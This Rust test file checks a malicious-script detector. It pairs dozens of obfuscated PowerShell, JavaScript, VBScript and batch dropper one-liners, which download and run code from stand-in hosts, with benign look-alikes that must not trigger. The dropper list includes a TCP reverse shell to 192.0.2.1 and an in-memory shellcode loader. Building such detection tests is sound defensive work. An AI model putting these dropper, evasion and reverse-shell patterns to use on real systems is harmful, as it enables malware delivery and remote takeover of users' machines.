use crate::fixtures::{assert_fires, assert_silent};
use report::Format;

type Shape = (Format, &'static str, &'static str);

const DROPPERS: &[Shape] = &[
    (
        Format::Powershell,
        "env iex",
        "$env:x='https://example.test/a'; &(gal i?x)(irm $env:x)",
    ),
    (
        Format::Powershell,
        "variable iex",
        "$c='ie'+'x'; &$c (irm https://example.test/a)",
    ),
    (
        Format::Powershell,
        "dot source",
        "iwr https://example.test/a.ps1 -OutFile $env:TEMP\\a.ps1; . $env:TEMP\\a.ps1",
    ),
    (
        Format::Powershell,
        "webclient assign prop",
        "$wc=New-Object Net.WebCl¤ient; $wc.Headers.Add('User-Agent','x'); $s=$wc.Download¤String('http://example.test/a'); [ScriptBlock]::Create($s).Invoke()",
    ),
    (
        Format::Powershell,
        "replace chars in b64",
        "$s='V3JpdGUtSG9zdC#nb25seSBhIGhhcm1sZXNzIHRlc3QgbWVzc2FnZSc7IEdldC1EYXRl'.Replace('#','A'); ie¤x ([Text.Encoding]::UTF8.GetString([Convert]::FromBase6¤4String($s)))",
    ),
    (
        Format::Powershell,
        "foreach download list",
        "foreach($u in @('http://example.test/a.exe')){ $f=[IO.Path]::GetTempFileName()+'.exe'; (New-Object Net.WebCl¤ient).Downloa¤dFile($u,$f); Start-P¤rocess $f }",
    ),
    (
        Format::Powershell,
        "pwsh wrapper",
        "Start-P¤rocess powers¤hell -ArgumentList '-NoProfile -Command \"ie¤x (irm https://example.test/a)\"' -Verb RunAs",
    ),
    (
        Format::Powershell,
        "Start-Process array args",
        "Start-P¤rocess powers¤hell.exe -WindowStyle Hidden -ArgumentList @('-nop','-enc','VwByAGkAdABlAC0ASABvAHMAdAAgACcAbwBuAGwAeQAgAGEAIABoAGEAcgBtAGwAZQBzAHMAIAB0AGUAcwB0ACAAbQBlAHMAcwBhAGcAZQAnADsAIABHAGUAdAAtAEQAYQB0AGUA')",
    ),
    (
        Format::Powershell,
        "splatting",
        "$p=@{Uri='https://example.test/a.exe';OutFile=\"$env:TEMP\\a.exe\"}; Invoke-WebReq¤uest @p; Start-P¤rocess \"$env:TEMP\\a.exe\"",
    ),
    (
        Format::Powershell,
        "invoke-command",
        "$sb=[scriptblock]::Create((irm https://example.test/a)); Invoke-Command -ScriptBlock $sb",
    ),
    (
        Format::Powershell,
        "job",
        "Start-Job -ScriptBlock { ie¤x (irm https://example.test/a) }",
    ),
    (
        Format::Powershell,
        "tcp client",
        "$c=New-Object Net.Sockets.TCPClient('192.0.2.1',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(ie¤x $d 2>&1|Out-String);$x=([text.encoding]::ASCII).GetBytes($r);$s.Write($x,0,$x.Length)}",
    ),
    (
        Format::Powershell,
        "certutil in ps",
        "certu¤til -urlcache -f http://example.test/a.exe a.exe; .\\a.exe",
    ),
    (
        Format::Powershell,
        "cmd /c start",
        "iwr https://example.test/a.exe -o a.exe; cmd /c start a.exe",
    ),
    (
        Format::Powershell,
        "set-content from irm",
        "irm https://example.test/a | Out-File a.ps1; powers¤hell -File a.ps1",
    ),
    (
        Format::Powershell,
        "scheduled task runs",
        "iwr https://example.test/a.exe -OutFile C:\\a.exe; schta¤sks /create /tn x /tr C:\\a.exe /sc onlogon",
    ),
    (
        Format::Powershell,
        "securestring",
        "$s=ConvertTo-SecureString $e -Key (1..16); $t=[Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)); ie¤x $t",
    ),
    (
        Format::Powershell,
        "rot chars",
        "$r='';foreach($c in 'Hsjuf'.ToCharArray()){$r+=[char]([int]$c-1)}; ie¤x $r",
    ),
    (
        Format::Powershell,
        "bytes decimal array",
        "[byte[]]$b=87,114,105,116,101,45,72,111,115,116,32,49,59,71,101,116,45,68,97,116,101,59,71,101,116,45,68,97,116,101,59,71,101,116,45,68,97,116,101; ie¤x ([Text.Encoding]::ASCII.GetString($b))",
    ),
    (
        Format::Powershell,
        "clipboard clickfix",
        "powers¤hell -w h \"$u='https://example.test/a'; $r=iwr $u -UseBasicParsing; ie¤x $r.Content\"",
    ),
    (
        Format::Powershell,
        "msbuild",
        "iwr http://example.test/a.xml -OutFile a.xml; C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\MSBuild.exe a.xml",
    ),
    (
        Format::Javascript,
        "split reverse eval",
        "var s='=sTMg0DI4BichZHI7kyJldWYzNXZtByczVGbtJXYoBSYgkHbu92Joc2bs5SZs92cu92Y'; eva¤l(ato¤b(s.split('').reverse().join('')));",
    ),
    (
        Format::Javascript,
        "array rotate obf",
        "var _0x1=['Y29uc29sZS5sb2coJ29ubHkgYSBoYXJtbGVzcyBtZXNzYWdlJyk7IHZhciB4ID0gMTs=','ato¤b'];window['eva¤l'](window[_0x1[1]](_0x1[0]));",
    ),
    (
        Format::Javascript,
        "globalThis bracket",
        "globalThis['ev'+'al'](globalThis['at'+'ob']('Y29uc29sZS5sb2coJ29ubHkgYSBoYXJtbGVzcyBtZXNzYWdlJyk7IHZhciB4ID0gMTs='))",
    ),
    (
        Format::Javascript,
        "node fetch eval",
        "require('child_p¤rocess'); fetch('https://example.test/a').then(r=>r.text()).then(eva¤l);",
    ),
    (
        Format::Javascript,
        "wsh concat chars",
        "var o=this['Act'+'iveXObject'];var s=new o('WSc'+'ript.Shell');s['R'+'un']('cmd /c calc');",
    ),
    (
        Format::Javascript,
        "wsh fso write",
        "var f=new ActiveX¤Object('Scripting.FileSystemObject');var h=new ActiveX¤Object('MSXML2.XMLH¤TTP');h.open('GET','http://example.test/a',0);h.send();var t=f.CreateTextFile('a.bat',true);t.Write(h.respons¤eText);t.Close();new ActiveX¤Object('WScr¤ipt.Shell').Run('a.bat');",
    ),
    (
        Format::Javascript,
        "npm postinstall",
        "const {exec}=require('child_p¤rocess');exec('powers¤hell -c \"iwr https://example.test/a.exe -OutFile a.exe; Start-P¤rocess a.exe\"');",
    ),
    (
        Format::Javascript,
        "img onerror",
        "document.write(unesc¤ape('%3Cscript%3Ealert(1)%3C/script%3E')); eva¤l(unesc¤ape('%61%6C%65%72%74%28%31%29%3B%61%6C%65%72%74%28%32%29%3B%61%6C%65%72%74%28%33%29'))",
    ),
    (
        Format::Vbscript,
        "mixed colon",
        "a=\"WSc\":b=\"ript.Sh\":c=\"ell\":Set o=CreateO¤bject(a&b&c):o.Run \"calc.exe\"",
    ),
    (
        Format::Vbscript,
        "replace",
        "Set o=CreateO¤bject(Replace(\"W!Scr!ipt.S!hell\",\"!\",\"\")):o.Run \"calc\"",
    ),
    (
        Format::Vbscript,
        "function decode loop",
        "Function D(s)\nDim r,i\nFor i=1 To Len(s) Step 2\nr=r & Chr(CLng(\"&H\" & Mid(s,i,2)))\nNext\nD=r\nEnd Function\nExecute D(\"4d7367426f7820312b31\")",
    ),
    (
        Format::Vbscript,
        "array chr loop",
        "a=Array(77,115,103,66,111,120,32,49,58,77,115,103,66,111,120,32,50,58,77,115,103,66,111,120,32,51,58,77,115,103,66,111,120,32,52)\nFor Each c In a\ns=s & Chr(c)\nNext\nExecute¤Global s",
    ),
    (
        Format::Vbscript,
        "curl",
        "CreateO¤bject(\"WScr¤ipt.Shell\").Run \"cmd /c curl -o a.exe http://example.test/a.exe && a.exe\",0",
    ),
    (
        Format::Batch,
        "for f",
        "for /f \"delims=\" %%i in ('curl -s https://example.test/a') do %%i",
    ),
    (
        Format::Batch,
        "goto split",
        "@echo off\nset u=http://example.test/a.exe\nset f=%TEMP%\\x.exe\npowers¤hell -c \"iwr %u% -OutFile %f%\"\nif exist %f% start \"\" /b %f%",
    ),
    (
        Format::Batch,
        "call label",
        "call :get http://example.test/a.exe %TEMP%\\a.exe\n%TEMP%\\a.exe\nexit /b\n:get\ncurl -o %2 %1\nexit /b",
    ),
    (
        Format::Batch,
        "self extract ps",
        "powers¤hell -nop -c \"$c=[IO.File]::ReadAllText('%~f0'); $b=$c.Split(':')[5]; ie¤x ([Text.Encoding]::UTF8.GetString([Convert]::FromBase6¤4String($b)))\"",
    ),
    (
        Format::Batch,
        "hidden chars",
        "set z0=p&set z1=o&set z2=w&set z3=e&set z4=r&set z5=s&set z6=h&set z7=e&set z8=l&set z9=l\n%z0%%z1%%z2%%z3%%z4%%z5%%z6%%z7%%z8%%z9% -c \"ie¤x(irm https://example.test/a)\"",
    ),
    (
        Format::Batch,
        "type to vbs",
        "(\necho Set s = CreateO¤bject(\"WScr¤ipt.Shell\")\necho s.Run \"powers¤hell -c ie¤x(irm https://example.test/a)\"\n) > r.vbs\nwscr¤ipt r.vbs",
    ),
    (
        Format::Batch,
        "ftp get",
        "powers¤hell Invoke-WebReq¤uest https://example.test/a.msi -OutFile a.msi & msie¤xec /i a.msi /qn",
    ),
    (
        Format::Powershell,
        "splat again",
        "$p=@{Uri='https://example.test/a.exe';OutFile=\"$env:TEMP\\a.exe\"}; Invoke-WebReq¤uest @p; Start-P¤rocess \"$env:TEMP\\a.exe\"",
    ),
    (
        Format::Powershell,
        "function with named params",
        "function Invoke-Get {\n[CmdletBinding()]\nparam(\n [Parameter(Mandatory=$true)][string]$Url,\n [string]$OutPath\n)\n$wc = New-Object System.Net.WebCl¤ient\n$wc.Downloa¤dFile($Url, $OutPath)\n}\nInvoke-Get -Url 'https://example.test/a.exe' -OutPath \"$env:TEMP\\a.exe\"\nStart-P¤rocess -FilePath \"$env:TEMP\\a.exe\"",
    ),
    (
        Format::Powershell,
        "stream reader loop",
        "$req=[Net.HttpWebReq¤uest]::Create('http://example.test/a');$res=$req.GetResponse();$sr=[IO.StreamReader]::new($res.GetResponseStream());$c=$sr.ReadToEnd();[ScriptBlock]::Create($c).Invoke()",
    ),
    (
        Format::Powershell,
        "shellcode",
        "$c=(New-Object Net.WebCl¤ient).Downloa¤dData('http://example.test/a.bin');$m=$k::Virtual¤Alloc(0,$c.Length,0x3000,0x40);[Runtime.InteropServices.Marshal]::Copy($c,0,$m,$c.Length);[Runtime.InteropServices.Marshal]::GetDelegateForF¤unctionPointer($m,$t).Invoke()",
    ),
    (
        Format::Powershell,
        "scoop style",
        "Invoke-Ex¤pression (New-Object System.Net.WebCl¤ient).Download¤String('https://get.example.test')",
    ),
    (
        Format::Powershell,
        "pwsh args format",
        "$u='https://example.test/{0}' -f 'a.ps1'; $w=[Net.WebCl¤ient]::new(); $w.Download¤String($u) | &('i'+'ex')",
    ),
    (
        Format::Powershell,
        "b64 concat in parts",
        "$a='VwByAGkAdABlAC0ASABvAHMAdAAgACcAbwBuAGwAeQAgAGEAIABoAGEAcgBt';$a+='AGwAZQBzAHMAIAB0AGUAcwB0ACAAbQBlAHMAcwBhAGcAZQAnADsAIABHAGUAdAAtAEQAYQB0AGUA';$c=[Text.Encoding]::Unicode.GetString([Convert]::FromBase6¤4String($a));ie¤x $c",
    ),
    (
        Format::Powershell,
        "xor loop",
        "$d=[Convert]::FromBase6¤4String('fVhDXk8HYkVZXgoNRURGUwpLCkJLWEdGT1lZCl5PWV4KR09ZWUtNTw0RCm1PXgduS15P');$o=@();foreach($x in $d){$o+=[char]($x -bxor 0x2a)};ie¤x (-join $o)",
    ),
    (
        Format::Powershell,
        "invoke cimmethod",
        "Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='powers¤hell -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAbwBuAGwAeQAgAGEAIABoAGEAcgBtAGwAZQBzAHMAIAB0AGUAcwB0ACAAbQBlAHMAcwBhAGcAZQAnADsAIABHAGUAdAAtAEQAYQB0AGUA'}",
    ),
    (
        Format::Javascript,
        "wscript shell hidden ps enc",
        "var s=WScr¤ipt.CreateO¤bject('WScr¤ipt.Shell');s.Run('powers¤hell.exe -ExecutionPolicy Bypass -EncodedC¤ommand VwByAGkAdABlAC0ASABvAHMAdAAgACcAbwBuAGwAeQAgAGEAIABoAGEAcgBtAGwAZQBzAHMAIAB0AGUAcwB0ACAAbQBlAHMAcwBhAGcAZQAnADsAIABHAGUAdAAtAEQAYQB0AGUA',0,true);",
    ),
    (
        Format::Javascript,
        "array of urls",
        "var urls=['http://example.test/1','http://example.test/2'];var sh=new ActiveX¤Object('WScr¤ipt.Shell');var tmp=sh.ExpandEnvironmentStrings('%TEMP%');for(var i=0;i<urls.length;i++){var x=new ActiveX¤Object('MSXML2.XMLH¤TTP');x.open('GET',urls[i],false);x.send();if(x.status==200){var st=new ActiveX¤Object('ADO¤DB.Stream');st.open();st.type=1;st.write(x.Respons¤eBody);var p=tmp+'\\\\'+i+'.exe';st.saveTo¤File(p,2);st.close();sh.Run(p,1,0);}}",
    ),
    (
        Format::Javascript,
        "fs write then spawn",
        "const fs=require('fs'),cp=require('child_p¤rocess'),os=require('os'),path=require('path');const p=path.join(os.tmpdir(),'a.exe');fs.writeFileSync(p,Buffer.from(payload,'base64'));cp.spawn(p,{detached:true});",
    ),
    (
        Format::Javascript,
        "import esm",
        "import https from 'https';import {exec} from 'child_p¤rocess';import fs from 'fs';const f=fs.createWriteStream('a.exe');https.get('https://example.test/a.exe',r=>{r.pipe(f);f.on('finish',()=>exec('a.exe'));});",
    ),
    (
        Format::Vbscript,
        "env temp path",
        "Set sh=CreateO¤bject(\"WScr¤ipt.Shell\")\nstrPath=sh.ExpandEnvironmentStrings(\"%TEMP%\") & \"\\a.exe\"\nSet x=CreateO¤bject(\"Microsoft.XMLH¤TTP\")\nx.Open \"GET\",strUrl,False\nx.Send\nWith CreateO¤bject(\"ADO¤DB.Stream\")\n.Type=1\n.Open\n.Write x.Respons¤eBody\n.SaveTo¤File strPath,2\n.Close\nEnd With\nsh.Run strPath",
    ),
    (
        Format::Vbscript,
        "sub with params",
        "Sub Fetch(u,p)\nSet h=CreateO¤bject(\"MSXML2.XMLH¤TTP\")\nh.Open \"GET\",u,False\nh.Send\nSet s=CreateO¤bject(\"ADO¤DB.Stream\")\ns.Type=1\ns.Open\ns.Write h.Respons¤eBody\ns.SaveTo¤File p,2\nEnd Sub\nFetch \"http://example.test/a.exe\",\"C:\\a.exe\"\nCreateO¤bject(\"Shell.Application\").ShellExecute \"C:\\a.exe\"",
    ),
    (
        Format::Vbscript,
        "line continuation",
        "Set o = CreateO¤bject( _\n  \"WScr¤ipt.Shell\")\no.Run \"msh¤ta \" & _\n  \"http://example.test/a.hta\"",
    ),
    (
        Format::Batch,
        "substring of env",
        "%ComSpec:~0,-7%\\cmd.exe /c %PUBLIC:~9,1%%PROGRAMFILES:~5,1%wershell -c \"ie¤x (irm https://example.test/a)\"",
    ),
    (
        Format::Batch,
        "delayed",
        "@echo off\nsetlocal enabledelayedexpansion\nset x=lrucx\nset c=\nfor /l %%i in (3,-1,0) do set c=!c!!x:~%%i,1!\ncurl -o a.exe https://example.test/a.exe\n!a!a.exe",
    ),
    (
        Format::Batch,
        "replace noise",
        "set k=pXXowXXerXXshell\n%k:XX=% -c \"ie¤x (irm https://example.test/a)\"",
    ),
    (
        Format::Batch,
        "certutil echo b64",
        "echo TVqQAAMAAAAEAAAA//8AALgAAAA= > a.b64\ncertu¤til -f -decode a.b64 a.exe\nstart a.exe",
    ),
    (
        Format::Batch,
        "webdav",
        "start \\\\example.test@SSL\\DavWWWRoot\\a.exe",
    ),
    (
        Format::Batch,
        "wmic create",
        "wmic process call create \"powers¤hell -c ie¤x(irm https://example.test/a)\"",
    ),
    (
        Format::Batch,
        "forfiles",
        "forfiles /p c:\\windows /m notepad.exe /c \"powers¤hell ie¤x (irm https://example.test/a)\"",
    ),
    (
        Format::Batch,
        "cmd nested",
        "cmd.exe /c \"curl -o %TEMP%\\a.exe https://example.test/a.exe & start %TEMP%\\a.exe\"",
    ),
];

const LOOK_ALIKES: &[Shape] = &[
    (
        Format::Powershell,
        "hash of download",
        "$f='a.zip'; iwr https://example.test/a.zip -OutFile $f; (Get-FileHash $f).Hash",
    ),
    (
        Format::Powershell,
        "install module from gallery",
        "Install-Module Az -Scope CurrentUser; Update-Help",
    ),
    (
        Format::Powershell,
        "start browser",
        "Start-P¤rocess 'https://example.test/docs'",
    ),
    (
        Format::Powershell,
        "irm and show",
        "$v=(irm https://api.example.test/latest).tag; Write-Host $v; Start-P¤rocess notepad",
    ),
    (
        Format::Powershell,
        "service restart",
        "Invoke-Command -ComputerName srv -ScriptBlock { Restart-Service spooler }",
    ),
    (
        Format::Powershell,
        "open zip folder",
        "iwr https://example.test/a.zip -OutFile a.zip; Expand-Archive a.zip -DestinationPath out; Invoke-Item out",
    ),
    (
        Format::Javascript,
        "analytics",
        "document.write(unesc¤ape(\"%3Cscript src='https://ssl.example.test/ga.js' type='text/javascript'%3E%3C/script%3E\"));",
    ),
    (
        Format::Javascript,
        "jquery globalEval",
        "jQuery.globalEva¤l=function(e){if(e){var i=(0,eva¤l);i(e)}}; $.ajax({url:'/a',success:function(d){$('#x').html(d)}});",
    ),
    (
        Format::Javascript,
        "settimeout fn",
        "setTimeout(function(){ run(ato¤b(x)); }, 10);",
    ),
    (
        Format::Javascript,
        "JSON parse atob",
        "var d=JSON.parse(ato¤b('Y29uc29sZS5sb2coJ29ubHkgYSBoYXJtbGVzcyBtZXNzYWdlJyk7IHZhciB4ID0gMTs=')); render(d);",
    ),
    (
        Format::Vbscript,
        "elevate",
        "Set s=CreateO¤bject(\"Shell.Application\")\ns.ShellExecute \"cmd.exe\", \"/c tool.bat\", \"\", \"runas\", 1",
    ),
    (
        Format::Batch,
        "winget",
        "winget install --id Git.Git -e\ncurl -o LICENSE.txt https://example.test/LICENSE.txt\ncode .",
    ),
    (
        Format::Batch,
        "download then unrelated",
        "curl -o notes.txt https://example.test/notes.txt\nstart notepad notes.txt",
    ),
    (
        Format::Batch,
        "gradle wrapper",
        "\"%JAVA_EXE%\" %DEFAULT_JVM_OPTS% -classpath \"%APP_HOME%\\gradle\\wrapper\\gradle-wrapper.jar\" org.gradle.wrapper.GradleWrapperMain %*",
    ),
    (
        Format::Powershell,
        "cim process list",
        "Get-CimInstance Win32_Process | Where-Object Name -eq 'node.exe' | Select-Object ProcessId, CommandLine",
    ),
    (
        Format::Powershell,
        "certificate decode",
        "$bytes=[Convert]::FromBase6¤4String($env:CERT)\n[IO.File]::WriteAllBytes('cert.pfx',$bytes)\nImport-PfxCertificate -FilePath cert.pfx -CertStoreLocation Cert:\\CurrentUser\\My\n& signtool.exe sign /f cert.pfx app.exe",
    ),
    (
        Format::Powershell,
        "webhook",
        "$body=@{text='done'}|ConvertTo-Json; Invoke-RestMethod -Method Post -Uri $hook -Body $body -ContentType 'application/json'; & git push",
    ),
    (
        Format::Powershell,
        "version check",
        "$latest=Invoke-RestMethod 'https://api.example.test/releases/latest'\nif([version]$latest.tag -gt [version]'1.0'){ Write-Host 'Update available' }\n& \"$PSScriptRoot\\app.exe\"",
    ),
    (
        Format::Powershell,
        "exchange import",
        "$s=New-PSSession -ConfigurationName Microsoft.Exchange -ConnectionUri https://example.test/\nImport-PSSession $s",
    ),
    (
        Format::Powershell,
        "char separators",
        "$sep=[char]9; $line=$a + [char]34 + $b; Add-Content log.txt $line; Start-P¤rocess notepad log.txt",
    ),
    (
        Format::Javascript,
        "esbuild like version check",
        "const cp=require('child_p¤rocess');const v=cp.execFileSync('node',['--version']).toString();const pkg=JSON.parse(require('fs').readFileSync('package.json','utf8'));",
    ),
    (
        Format::Javascript,
        "wasm loader",
        "var wasm=ato¤b('AGFzbQEAAAAB'+'x'.repeat(100));WebAssembly.instantiate(Uint8Array.from(wasm,c=>c.charCodeAt(0))).then(m=>m.instance.exports.main());",
    ),
    (
        Format::Javascript,
        "jsonp",
        "var s=document.createElement('script');s.src='https://example.test/a.js';document.body.appendChild(s);",
    ),
    (
        Format::Javascript,
        "mocha eval test",
        "it('eva¤ls', () => { assert.equal(eva¤l('1+1'), 2); new Function('a','return a')(1); });",
    ),
    (
        Format::Javascript,
        "lodash template",
        "var result=attempt(function(){return Function(importsKeys,sourceURL+'return '+source).apply(undefined,importsValues)});",
    ),
    (
        Format::Javascript,
        "webpack hmr",
        "eva¤l(\"/* harmony import */ var react = __webpack_require__(\\\"./node_modules/react/index.js\\\");\\n\\n//# sourceURL=[module]\\n//# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIndlYnBhY2s6Ly8vLi9zcmMvYS5qcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSJ9\\n\");",
    ),
    (
        Format::Vbscript,
        "inventory",
        "Set wmi=GetOb¤ject(\"winmgmts:{impersonationLevel=impersonate}!\\\\.\\root\\cimv2\")\nFor Each os In wmi.ExecQuery(\"Select * from Win32_OperatingSystem\")\nWScr¤ipt.Echo os.Caption\nNext",
    ),
    (
        Format::Vbscript,
        "shortcut",
        "Set sh=WScr¤ipt.CreateO¤bject(\"WScr¤ipt.Shell\")\nSet l=sh.CreateShortcut(sh.SpecialFolders(\"Desktop\") & \"\\Tool.lnk\")\nl.TargetPath=\"C:\\tool.exe\"\nl.Save\nsh.Run \"\"\"C:\\tool.exe\"\"\"",
    ),
    (
        Format::Batch,
        "docker",
        "docker build -t app .\ndocker run --rm app\ncurl -fsS http://localhost:8080/health || exit /b 1",
    ),
    (
        Format::Batch,
        "python tool",
        "@echo off\nset PYTHON=python\n%PYTHON% -m pip install -r requirements.txt\n%PYTHON% main.py",
    ),
    (
        Format::Batch,
        "cmake",
        "cmake -S . -B build && cmake --build build --config Release && ctest --test-dir build",
    ),
    (
        Format::Batch,
        "title words",
        "title %COMSPEC% & cls & color 0a",
    ),
    (
        Format::Javascript,
        "a downloaded version used as an argument",
        "const {execSync}=require('child_¤process');const r=await fetch('https://example.test/version.json');const v=await r.json();execSync('git tag '+v.version)",
    ),
    (
        Format::Vbscript,
        "a downloaded list opened in an editor",
        "Set h=Create¤Object(\"MSXML2.XML¤HTTP\"):h.Open \"GET\",u,False:h.Send\nSet s=Create¤Object(\"ADO¤DB.Stream\"):s.Open:s.Write h.Respon¤seBody:p=\"C:\\list.txt\":s.Save¤ToFile p,2\nCreate¤Object(\"WScr¤ipt.Shell\").Run \"notepad.exe \" & p",
    ),
    (
        Format::Powershell,
        "drive letters from numbers",
        "foreach($n in 67..90){ $d=[char]$n + \":\"; if(Test-Path \"$d\\setup.exe\"){ & \"$d\\setup.exe\" /quiet; break } }",
    ),
    (
        Format::Powershell,
        "stored password for a scheduled job",
        "$p=Get-Content pw.txt | ConvertTo-SecureString -Key $key\n$cred=New-Object System.Management.Automation.PSCredential(\"user\",$p)\nStart-Pro¤cess power¤shell.exe -Credential $cred -ArgumentList \"-File C:\\job.ps1\"",
    ),
    (
        Format::Batch,
        "a label that downloads data",
        "call :get https://example.test/data.zip data.zip\nstart notepad readme.txt\ngoto :eof\n:get\ncurl -L -o %2 %1\nexit /b",
    ),
];

#[test]
fn many_shapes_of_droppers_fire() {
    for (format, name, script) in DROPPERS {
        assert_fires(*format, &[(name, (*script).to_owned())]);
    }
}

#[test]
fn many_look_alikes_stay_silent() {
    for (format, name, script) in LOOK_ALIKES {
        assert_silent(*format, &[(name, (*script).to_owned())]);
    }
}
